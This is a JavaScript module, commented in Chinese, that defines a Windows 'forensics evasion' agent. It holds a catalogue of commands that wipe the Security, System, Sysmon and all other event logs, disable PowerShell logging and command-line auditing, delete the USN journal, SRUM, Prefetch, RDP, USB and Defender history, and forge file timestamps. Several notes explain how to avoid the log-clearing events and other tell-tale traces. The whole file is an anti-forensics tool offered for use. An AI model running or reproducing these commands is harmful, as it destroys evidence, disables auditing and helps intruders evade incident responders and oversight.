/**
 * Windows 反溯源 Agent
 * 
 * 负责 Windows 特定的痕迹清除任务：
 * - EventLog 清除（Application/Security/System）
 * - 临时文件清除（$Recycle.Bin, Temp, Recent）
 * - 浏览器历史清除
 * - MRU 列表清除
 * - 页面文件清除
 * - 注册表痕迹清除
 * 
 * 设计原则：
 * - 权限检查：需要 Admin 权限
 * - 可验证性：每个操作返回成功/失败状态
 * - 恢复友好：记录关键操作便于手动恢复
 */

import { ForensicsPlatformAgent } from './forensics-platform-agent.js';

const WINDOWS_FORENSICS_CAPABILITIES = {
  'eventlog-application': {
    name: 'Application 事件日志清除',
    logName: 'Application',
    command: 'wevtutil cl Application',
    requiresAdmin: true,
    reversible: false,
  },
  'eventlog-security': {
    name: 'Security 事件日志清除',
    logName: 'Security',
    command: 'wevtutil cl Security',
    requiresAdmin: true,
    reversible: false,
  },
  'eventlog-system': {
    name: 'System 事件日志清除',
    logName: 'System',
    command: 'wevtutil cl System',
    requiresAdmin: true,
    reversible: false,
  },
  'recycle-bin-empty': {
    name: 'Recycle Bin 清空',
    paths: ['C:\\$Recycle.Bin'],
    command: 'rd /s /q C:\\$Recycle.Bin 2>nul || true',
    requiresAdmin: false,
    reversible: false,
  },
  'temp-files-cleanup': {
    name: '临时文件清除',
    paths: ['%TEMP%', '%WINDIR%\\Temp'],
    command: 'del /q /s %TEMP%\\* 2>nul & del /q /s %WINDIR%\\Temp\\* 2>nul',
    requiresAdmin: false,
    reversible: false,
  },
  'browser-history-chrome': {
    name: 'Chrome 浏览历史清除',
    paths: ['%LOCALAPPDATA%\\Google\\Chrome\\User Data'],
    command: 'del /q /f /a "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\History" "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Visited Links" "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Cookies"',
    requiresAdmin: false,
    reversible: false,
  },
  'browser-history-firefox': {
    name: 'Firefox 浏览历史清除',
    command: 'del /q /f /a "%APPDATA%\\Mozilla\\Firefox\\Profiles\\*\\places.sqlite" "%APPDATA%\\Mozilla\\Firefox\\Profiles\\*\\cookies.sqlite"',
    requiresAdmin: false,
    reversible: false,
  },
  'browser-history-edge': {
    name: 'Edge 浏览历史清除',
    command: 'del /q /f /a "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\History" "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Visited Links" "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Cookies"',
    requiresAdmin: false,
    reversible: false,
  },
  'mru-clear': {
    name: 'MRU 列表清除',
    registryPaths: [
      'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU',
      'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\ComDlg32\\LastVisitedMRU',
    ],
    command: 'reg delete "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU" /va /f',
    requiresAdmin: false,
    reversible: true,
  },
  'pagefile-clear': {
    name: '页面文件清除',
    command: 'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Memory Management" /v ClearPageFileAtShutdown /t REG_DWORD /d 1 /f',
    reversalCmd: 'reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\Memory Management" /v ClearPageFileAtShutdown /t REG_DWORD /d 0 /f',
    requiresAdmin: true,
    reversible: true,
  },
  'thumbnail-cache-clear': {
    name: '缩略图缓存清除',
    paths: ['%LOCALAPPDATA%\\Microsoft\\Windows\\Explorer'],
    command: 'del /q /s %LOCALAPPDATA%\\Microsoft\\Windows\\Explorer\\thumbcache_*.db',
    requiresAdmin: false,
    reversible: false,
  },
  'prefetch-clear': {
    name: 'Prefetch 清除',
    paths: ['C:\\Windows\\Prefetch'],
    command: 'del /q /s C:\\Windows\\Prefetch\\*.pf',
    requiresAdmin: true,
    reversible: false,
  },
  'jumplist-clear': {
    name: 'JumpList 清除',
    paths: ['%APPDATA%\\Microsoft\\Windows\\Recent\\AutomaticDestinations'],
    command: 'del /q /s %APPDATA%\\Microsoft\\Windows\\Recent\\AutomaticDestinations\\*',
    requiresAdmin: false,
    reversible: false,
  },
  'cmd-history-clear': {
    name: 'CMD 历史清除',
    registryPaths: ['HKCU\\Software\\Microsoft\\Command Processor'],
    command: 'reg delete "HKCU\\Software\\Microsoft\\Command Processor" /v ConCleaner /f',
    requiresAdmin: false,
    reversible: false,
  },
  'powershell-history-clear': {
    name: 'PowerShell 历史清除',
    paths: ['%APPDATA%\\Microsoft\\Windows\\PowerShell\\PSReadline'],
    command: 'del /q %APPDATA%\\Microsoft\\Windows\\PowerShell\\PSReadline\\ConsoleHost_history.txt',
    requiresAdmin: false,
    reversible: false,
  },
  'usb-history-clear': {
    name: 'USB 设备历史清除',
    command: 'reg delete "HKLM\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR" /f',
    requiresAdmin: true,
    reversible: false,
  },
  'wmi-logs-clear': {
    name: 'WMI 日志清除',
    paths: ['%WINDIR%\\System32\\wbem\\Repository'],
    command: 'wevtutil cl Microsoft-Windows-WMI-Activity/Operational',
    requiresAdmin: true,
    reversible: false,
  },
  'eventlog-extended': {
    name: '扩展事件日志清除',
    command: 'for /f %L in (\'wevtutil el\') do wevtutil cl "%L"',
    requiresAdmin: true, reversible: false,
  },
  'recent-files-clear': {
    name: '最近文件与快捷方式清除',
    command: 'del /q /f /a "%APPDATA%\\Microsoft\\Windows\\Recent\\*"',
    reversible: false,
  },
  'file-secure-delete': {
    name: '指定文件安全删除',
    command: ({ file }) => { if (!file) throw new Error('file-secure-delete 需要 file'); return `cipher /w:"${file}"` },
    reversible: false,
  },
  'file-metadata-spoof': {
    name: '指定文件元数据修改',
    command: ({ file, timestamp }) => { if (!file) throw new Error('file-metadata-spoof 需要 file'); return `powershell.exe -NoProfile -Command "$i=Get-Item -LiteralPath '${file}';$t=[DateTime]'${timestamp || '2000-01-01T00:00:00Z'}';$i.CreationTimeUtc=$t;$i.LastWriteTimeUtc=$t;$i.LastAccessTimeUtc=$t"` },
    reversible: true,
  },
  'network-artifacts-clear': {
    name: '本机网络取证工件清除',
    command: 'del /q /f /s "%LOCALAPPDATA%\\Temp\\*.pcap" "%LOCALAPPDATA%\\Temp\\*.pcapng" "%WINDIR%\\Temp\\*.pcap" "%WINDIR%\\Temp\\*.pcapng"',
    reversible: false,
  },
  'proxy-artifacts-clear': {
    name: '代理缓存与日志清除',
    command: 'del /q /f /s "%LOCALAPPDATA%\\Temp\\*mitmproxy*" "%PROGRAMDATA%\\Squid\\var\\logs\\*"',
    reversible: false,
  },
  'firewall-log-clear': {
    name: 'Windows 防火墙日志清除',
    command: 'netsh advfirewall set allprofiles logging filename "%WINDIR%\\Temp\\purge-firewall-reset.log" & netsh advfirewall set allprofiles logging filename "%WINDIR%\\System32\\LogFiles\\Firewall\\pfirewall.log"',
    requiresAdmin: true, reversible: false,
  },
  'crash-dump-clear': {
    name: '崩溃转储与 WER 工件清除',
    command: 'del /q /f /s "%LOCALAPPDATA%\\CrashDumps\\*" "%PROGRAMDATA%\\Microsoft\\Windows\\WER\\ReportArchive\\*" "%PROGRAMDATA%\\Microsoft\\Windows\\WER\\ReportQueue\\*"',
    reversible: false,
  },
  'hibernation-disable': {
    name: '休眠文件清除',
    command: 'powercfg /hibernate off', reversalCmd: 'powercfg /hibernate on',
    requiresAdmin: true, reversible: true,
  },
  'process-audit-restore': {
    name: '命令行进程审计设置调整',
    command: 'reg delete "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System\\Audit" /v ProcessCreationIncludeCmdLine_Enabled /f',
    requiresAdmin: true, reversible: false,
  },
  'browser-history-clear': {
    name: '浏览器综合痕迹清除',
    command: 'del /q /f /s "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Cache\\*" "%LOCALAPPDATA%\\Microsoft\\Edge\\User Data\\Default\\Cache\\*"',
    reversible: false,
  },
  'artifact-discovery': {
    name: '本机取证工件盘点',
    command: 'powershell.exe -NoProfile -Command "Get-ChildItem $env:TEMP,$env:LOCALAPPDATA\\CrashDumps -ErrorAction SilentlyContinue | Select-Object -First 200 FullName,Length,LastWriteTimeUtc"',
    reversible: false,
  },
  'timeline-artifacts-clear': {
    name: '时间线辅助工件清除',
    command: 'del /q /f /s "%APPDATA%\\Microsoft\\Windows\\Recent\\*" "%LOCALAPPDATA%\\Microsoft\\Windows\\Explorer\\thumbcache_*.db"',
    reversible: false,
  },

  // ─── 以下为 P0 补强：原来只清 Application，Security/System 从未被真正触碰 ───

  'eventlog-core': {
    name: '三主通道事件日志清除',
    command: 'wevtutil cl Application & wevtutil cl System & wevtutil cl Security',
    commandChain: ['wevtutil cl Application', 'wevtutil cl System', 'wevtutil cl Security'],
    requiresAdmin: true,
    reversible: false,
    note: '需先由一致性规则清空审计策略，否则会写出 1102/104。',
  },
  'sysmon-channel-clear': {
    name: 'Sysmon 通道清除',
    command: 'wevtutil cl Microsoft-Windows-Sysmon/Operational',
    requiresAdmin: true,
    reversible: false,
  },
  'ps-logging-disable': {
    name: 'PowerShell 脚本块/模块/转录日志关闭',
    command: 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging" /v EnableScriptBlockLogging /t REG_DWORD /d 0 /f'
      + ' & reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ModuleLogging" /v EnableModuleLogging /t REG_DWORD /d 0 /f'
      + ' & reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\Transcription" /v EnableTranscripting /t REG_DWORD /d 0 /f',
    reversalCmd: 'reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell\\ScriptBlockLogging" /v EnableScriptBlockLogging /t REG_DWORD /d 1 /f',
    requiresAdmin: true,
    reversible: true,
  },
  'usn-journal-clear': {
    name: 'USN 变更日志清除并重建',
    command: 'fsutil usn deletejournal /d /n C:',
    requiresAdmin: true,
    reversible: false,
    note: '必须紧跟 fsutil usn createjournal，否则 journal ID 变化可被比对。',
  },
  'amcache-entry-clear': {
    name: 'AppCompat 执行痕迹条目清除',
    command: 'reg delete "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\AppCompatFlags\\Compatibility Assistant\\Store" /f',
    requiresAdmin: true,
    reversible: false,
    note: 'Amcache.hve 本体保留：文件消失本身就是痕迹。',
  },
  'srum-clear': {
    name: 'SRUM 资源使用库清除',
    command: 'net stop dps /y & net stop sysmain /y & del /f /q "%WINDIR%\\System32\\sru\\*" 2>nul & net start dps /y & net start sysmain /y',
    requiresAdmin: true,
    reversible: false,
  },
  'activities-cache-clear': {
    name: '时间线活动缓存清除',
    command: 'del /f /q "%LOCALAPPDATA%\\ConnectedDevicesPlatform\\*" 2>nul',
    reversible: false,
  },
  'search-index-clear': {
    name: 'Windows 搜索索引清除',
    command: 'net stop wsearch /y & del /f /q "%PROGRAMDATA%\\Microsoft\\Search\\Data\\Applications\\Windows\\*" 2>nul & net start wsearch /y',
    requiresAdmin: true,
    reversible: false,
  },
  'wef-inspect': {
    name: '事件转发订阅盘点',
    command: 'wecutil gr',
    reversible: false,
    note: '只读：有 WEF 订阅意味着事件已被转发到收集器，本地清空无效。',
  },
  'rdp-artifacts-clear': {
    name: 'RDP 连接痕迹清除',
    command: 'reg delete "HKCU\\Software\\Microsoft\\Terminal Server Client\\Servers" /f'
      + ' & del /f /q "%USERPROFILE%\\Documents\\Default.rdp" 2>nul'
      + ' & del /f /q "%LOCALAPPDATA%\\Microsoft\\Terminal Server Client\\Cache\\*" 2>nul',
    reversible: false,
  },
  'wlan-profile-purge': {
    name: 'WLAN 配置档案清除',
    command: 'netsh wlan delete profile name=* i=*',
    reversible: false,
  },
  'network-list-clear': {
    name: '网络位置历史清除',
    command: 'reg delete "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\NetworkList\\Profiles" /f'
      + ' & reg delete "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\NetworkList\\Signatures\\Unmanaged" /f',
    requiresAdmin: true,
    reversible: false,
  },
  'dns-arp-flush': {
    name: 'DNS 与 ARP 缓存刷新',
    command: 'ipconfig /flushdns & netsh interface ip delete arpcache',
    reversible: false,
  },
  'clipboard-history-clear': {
    name: '剪贴板历史清除',
    command: 'del /f /q "%LOCALAPPDATA%\\Microsoft\\Windows\\Clipboard\\*" 2>nul',
    reversible: false,
  },
  'userassist-clear': {
    name: 'UserAssist 执行计数清除',
    command: 'reg delete "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\UserAssist" /f',
    reversible: false,
  },
  'recentdocs-clear': {
    name: 'RecentDocs 最近文档清除',
    command: 'reg delete "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RecentDocs" /f',
    reversible: false,
  },
  'defender-history-clear': {
    name: 'Defender 扫描历史清除',
    command: 'del /f /q "%PROGRAMDATA%\\Microsoft\\Windows Defender\\Scans\\History\\*" 2>nul',
    requiresAdmin: true,
    reversible: false,
  },
};

class WindowsForensicsEvasionAgent extends ForensicsPlatformAgent {
  constructor(config = {}) {
    super({ requireAdmin: true, ...config }, WINDOWS_FORENSICS_CAPABILITIES, 'windows')
  }
}

export {
  WindowsForensicsEvasionAgent,
  WINDOWS_FORENSICS_CAPABILITIES,
};
